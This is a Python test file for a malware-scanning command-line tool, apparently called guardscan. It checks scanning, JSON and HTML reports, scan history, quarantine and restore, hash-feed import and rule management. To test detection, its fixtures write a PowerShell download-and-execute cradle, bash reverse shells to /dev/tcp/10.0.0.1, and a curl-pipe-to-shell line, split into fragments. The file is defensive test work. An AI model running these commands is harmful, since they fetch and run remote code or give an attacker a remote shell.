"""End-to-end CLI flows for M2 through the real entry point."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path

from tests.fixtures.builders import build_pe
from tests.test_cli import run_cli
from tests.threats import J


def test_json_out_history_and_cache(tmp_path: Path) -> None:
    proj, home = tmp_path / "proj", tmp_path / "home"
    proj.mkdir()
    (proj / "x.ps1").write_text(J(["IE", "X (New-Object Net.WebClient).Download", "String('http://h/a')\n"]))
    (proj / "ok.py").write_text("print(1)\n")

    first = run_cli([".", "--json", "-q", "--out", str(tmp_path / "r.html")], proj, home)
    assert first.returncode == 1, first.stderr
    body = json.loads(first.stdout)
    assert body["summary"]["critical"] == 1 and body["findings"][0]["rule_id"] == "GS-WIN-011"
    html = (tmp_path / "r.html").read_text(encoding="utf-8")
    assert "GS-WIN-011" in html and "<script" not in html

    second = json.loads(run_cli([".", "--json", "-q"], proj, home).stdout)
    assert second["files_cached"] == 2

    hist = run_cli(["history"], proj, home)
    assert hist.returncode == 0 and "Scan history" in hist.stdout and "2" in hist.stdout
    shown = run_cli(["history", "--show", "1"], proj, home)
    assert "GS-WIN-011" in shown.stdout
    assert run_cli(["history", "--show", "99"], proj, home).returncode == 2
    assert run_cli([".", "--out", "r.txt"], proj, home).returncode == 2


def test_quarantine_vault_restore(tmp_path: Path) -> None:
    proj, home = tmp_path / "proj", tmp_path / "home"
    proj.mkdir()
    sample = proj / "invoice.pdf.exe"
    sample.write_bytes(build_pe())
    q = run_cli(["quarantine", str(sample), "--yes", "--reason", "double extension"], proj, home)
    assert q.returncode == 0, q.stderr
    assert not sample.exists() and "quarantined #1" in q.stdout
    listing = run_cli(["vault", "list"], proj, home)
    assert "double extension" in listing.stdout
    assert hashlib.sha256(build_pe()).hexdigest()[:16] in listing.stdout
    r = run_cli(["restore", "1"], proj, home)
    assert r.returncode == 0 and sample.read_bytes() == build_pe()
    assert "The vault is empty." in run_cli(["vault", "list"], proj, home).stdout
    assert run_cli(["restore", "1"], proj, home).returncode == 2
    assert run_cli(["quarantine", str(proj / "missing.exe"), "--yes"], proj, home).returncode == 2


def test_import_hashes_then_scan_flags_known_bad(tmp_path: Path) -> None:
    proj, home = tmp_path / "proj", tmp_path / "home"
    proj.mkdir()
    blob = b"harmless bytes that a feed says are malware\n"
    (proj / "dropper.txt").write_bytes(blob)
    feed = tmp_path / "feed.txt"
    feed.write_text(hashlib.sha256(blob).hexdigest() + "\n")
    imported = run_cli(["rules", "import-hashes", str(feed)], proj, home)
    assert "added 1 new" in imported.stdout
    report = json.loads(run_cli([".", "--json", "-q"], proj, home).stdout)
    assert [f["rule_id"] for f in report["findings"]] == ["GS-HASH-001"]


def test_rules_commands(tmp_path: Path) -> None:
    home = tmp_path / "home"
    listing = run_cli(["rules", "list"], tmp_path, home)
    assert listing.returncode == 0 and "GS-LIN-030" in listing.stdout and "GS-SH-020" in listing.stdout
    tested = run_cli(["rules", "test"], tmp_path, home)
    assert tested.returncode == 0 and "17/17 rule files OK" in tested.stdout
    (home / "rules" / "custom" / "bad.yar").write_text("rule bad { condition: nope }")
    assert run_cli(["rules", "test"], tmp_path, home).returncode == 1
    assert run_cli(["rules", "disable", "bad"], tmp_path, home).returncode == 0
    assert run_cli(["rules", "test"], tmp_path, home).returncode == 0
    assert run_cli(["rules", "enable", "nope"], tmp_path, home).returncode == 2


def test_interactive_quarantine_prompts_only_threshold_files(tmp_path, monkeypatch) -> None:
    import io
    import sys

    from guardscan import cli
    from guardscan.config import ScanConfig
    from guardscan.db import Database
    from guardscan.engine import run
    from guardscan.models import Severity
    from guardscan.report.terminal import make_console

    proj, home = tmp_path / "proj", tmp_path / "home"
    proj.mkdir()
    (proj / "evil.sh").write_text(J(["bash -i >& /dev/", "tcp/10.0.0.1/1 0>&1\n"]))
    (proj / "meh.sh").write_text(J(["cu", "rl -fsSL https://get.example.com | sh\n"]))  # LOW only
    from guardscan.config import resolve_data_dir

    data_dir = resolve_data_dir(home)
    report = run(ScanConfig(root=proj, data_dir=data_dir))
    asked: list[str] = []
    monkeypatch.setattr(sys, "stdin", type("TTY", (io.StringIO,), {"isatty": lambda self: True})())
    monkeypatch.setattr(cli.typer, "confirm", lambda prompt, **kw: asked.append(prompt) or True)
    db = Database(data_dir / "guardscan.db")
    try:
        cli._offer_quarantine(db, data_dir, report, Severity.HIGH, make_console(ascii_mode=True, stderr=True))
        assert len(asked) == 1 and "evil.sh" in asked[0]
        assert not (proj / "evil.sh").exists() and (proj / "meh.sh").exists()
        assert len(db.quarantine_entries()) == 1
    finally:
        db.close()


def test_closed_stdout_pipe_exits_quietly(tmp_path: Path) -> None:
    import os
    import subprocess
    import sys

    proj = tmp_path / "proj"
    proj.mkdir()
    for i in range(40):
        (proj / f"x{i}.sh").write_text(J(["bash -i >& /dev/", f"tcp/10.0.0.1/{i} 0>&1\n"]))
    env = os.environ | {"GUARDSCAN_HOME": str(tmp_path / "home"), "COLUMNS": "120"}
    proc = subprocess.Popen(
        [sys.executable, "-m", "guardscan", "-q"], cwd=proj, env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE
    )
    assert proc.stdout is not None and proc.stderr is not None
    proc.stdout.readline()
    proc.stdout.close()  # like `| head -1`
    stderr = proc.stderr.read().decode(errors="replace")
    assert proc.wait(timeout=60) == 1
    assert "Traceback" not in stderr, stderr


def test_confirm_treats_eof_as_no(monkeypatch) -> None:
    import typer

    from guardscan import cli

    monkeypatch.setattr(cli, "_interactive", lambda: True)

    def eof(*a, **k):
        raise typer.Abort()

    monkeypatch.setattr(cli.typer, "confirm", eof)
    assert cli._confirm("Activate?") is False


def test_deps_without_lockfiles_is_offline_and_clean(tmp_path: Path) -> None:
    (tmp_path / "proj").mkdir()
    (tmp_path / "proj" / "app.py").write_text("print('hi')\n")
    result = run_cli(["deps", "proj", "--json"], tmp_path, tmp_path / "home")
    assert result.returncode == 0, result.stderr
    assert json.loads(result.stdout)["findings"] == []
    assert "no lockfiles found" in result.stderr


def test_closed_stdout_pipe_on_help_exits_quietly() -> None:
    """`guardscan --help | head`: the reader closes the pipe before the help is written (Windows: EINVAL)."""
    import subprocess
    import sys as _sys

    proc = subprocess.Popen(
        [_sys.executable, "-m", "guardscan", "--help"], stdout=subprocess.PIPE, stderr=subprocess.PIPE
    )
    assert proc.stdout is not None and proc.stderr is not None
    proc.stdout.close()
    err = proc.stderr.read()
    # Windows (EINVAL) is handled by cli.run -> 0. On POSIX click itself catches EPIPE and exits 1 by design.
    assert proc.wait(timeout=60) == (0 if _sys.platform == "win32" else 1), err.decode(errors="replace")[-400:]
    assert b"Traceback" not in err and b"Errno" not in err


def test_report_unit_label() -> None:
    from guardscan.models import ScanReport

    base = dict(
        root="r",
        started_at="s",
        finished_at="f",
        duration_ms=1,
        files_total=3,
        files_scanned=3,
        files_cached=1,
        results=[],
        skipped=[],
        ruleset_digest="d",
    )
    assert ScanReport(**base).scanned_label() == "3 files scanned (1 cached)"
    host = ScanReport(**base, unit="autostart entries")
    assert host.scanned_label() == "3 autostart entries checked"
    assert "unit" not in host.model_dump()  # JSON report format unchanged
